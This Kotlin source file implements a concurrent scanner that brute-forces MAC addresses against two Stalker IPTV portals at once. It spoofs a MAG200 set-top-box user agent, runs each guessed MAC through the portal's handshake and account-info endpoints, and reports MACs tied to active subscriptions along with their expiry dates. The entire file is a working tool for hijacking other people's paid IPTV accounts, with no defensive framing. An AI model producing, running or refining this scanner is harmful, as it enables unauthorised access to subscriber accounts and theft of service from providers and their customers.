package com.example.portalscannerdual

import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.async
import kotlinx.coroutines.awaitAll
import kotlinx.coroutines.coroutineScope
import kotlinx.coroutines.delay
import kotlinx.coroutines.withContext
import okhttp3.OkHttpClient
import okhttp3.Request
import org.json.JSONObject
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicInteger

data class ScanResult(
    val mac: String,
    val valid: Boolean,
    val expires: String,
    val info: String,
    val host: String = ""
)

data class DualResult(
    val mac: String,
    val result1: ScanResult?,
    val result2: ScanResult?
)

class StalkerScanner {
    private val client = OkHttpClient.Builder()
        .connectTimeout(8, TimeUnit.SECONDS)
        .readTimeout(8, TimeUnit.SECONDS)
        .retryOnConnectionFailure(false)
        .build()

    private val magUa = "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG200 stbapp ver: 2 rev: 250 Safari/533.3"

    private fun portalBase(portal: String): String {
        var p = portal.trim().trimEnd('/')
        if (!p.endsWith("/c", ignoreCase = true)) p += "/c"
        return p
    }

    private fun hexToMac(prefix: String, n: Int): String {
        val s = n.toString(16).padStart(6, '0').uppercase()
        return "$prefix:${s.substring(0, 2)}:${s.substring(2, 4)}:${s.substring(4, 6)}"
    }

    suspend fun checkOne(portal: String, mac: String): ScanResult = withContext(Dispatchers.IO) {
        val base = portalBase(portal)
        val hostName = try {
            java.net.URI(base).host ?: base
        } catch (e: Exception) { base }

        try {
            val handshakeUrl = "$base/portal.php?type=stb&action=handshake&token=&JsHttpRequest=1-xml"
            val req1 = Request.Builder()
                .url(handshakeUrl)
                .header("User-Agent", magUa)
                .header("Cookie", "mac=$mac; stb_lang=en; timezone=Europe/London")
                .header("Referer", "$base/")
                .build()

            client.newCall(req1).execute().use { resp1 ->
                val body1 = resp1.body?.string() ?: ""
                val token = try {
                    JSONObject(body1).optJSONObject("js")?.optString("token") ?: ""
                } catch (e: Exception) { "" }

                if (token.isEmpty()) {
                    return@withContext ScanResult(mac, false, "", "handshake failed", hostName)
                }

                val infoUrl = "$base/portal.php?type=account_info&action=get_main_info&JsHttpRequest=1-xml"
                val req2 = Request.Builder()
                    .url(infoUrl)
                    .header("User-Agent", magUa)
                    .header("Cookie", "mac=$mac; stb_lang=en; timezone=Europe/London")
                    .header("Authorization", "Bearer $token")
                    .build()

                client.newCall(req2).execute().use { resp2 ->
                    val body2 = resp2.body?.string() ?: ""
                    val js = try {
                        val parsed = JSONObject(body2).opt("js")
                        when {
                            parsed is JSONObject -> parsed
                            parsed is org.json.JSONArray && parsed.length() > 0 -> parsed.getJSONObject(0)
                            else -> JSONObject()
                        }
                    } catch (e: Exception) { JSONObject() }

                    val endDate = js.optString("end_date", "")
                    val valid = endDate.isNotEmpty() || js.has("mac") || js.has("id") || js.has("phone")

                    ScanResult(mac, valid, endDate, if (valid) "active" else "inactive", hostName)
                }
            }
        } catch (e: Exception) {
            ScanResult(mac, false, "", "timeout/error", hostName)
        }
    }

    suspend fun scanDualRange(
        portal1: String,
        portal2: String,
        prefix: String,
        startHex: Int,
        endHex: Int,
        concurrencyPerHost: Int,
        delayMs: Long,
        onProgress: (tested: Int, total: Int, percent: Int, currentMac: String) -> Unit,
        onValidFound: (DualResult) -> Unit,
        isPaused: () -> Boolean,
        isCancelled: () -> Boolean
    ) = coroutineScope {
        val total = endHex - startHex + 1
        val counter = AtomicInteger(startHex)
        val tested = AtomicInteger(0)

        val workers = List(concurrencyPerHost) {
            async(Dispatchers.IO) {
                while (!isCancelled()) {
                    while (isPaused() && !isCancelled()) delay(150)
                    if (isCancelled()) break

                    val n = counter.getAndIncrement()
                    if (n > endHex) break

                    val mac = hexToMac(prefix, n)

                    val d1 = async { checkOne(portal1, mac) }
                    val d2 = async { checkOne(portal2, mac) }
                    val r1 = d1.await()
                    val r2 = d2.await()

                    val done = tested.incrementAndGet()
                    val pct = ((done.toDouble() / total) * 100).toInt()

                    withContext(Dispatchers.Main) {
                        onProgress(done, total, pct, mac)
                        if (r1.valid || r2.valid) {
                            onValidFound(DualResult(mac, r1, r2))
                        }
                    }
                    if (delayMs > 0) delay(delayMs)
                }
            }
        }
        workers.awaitAll()
    }
}
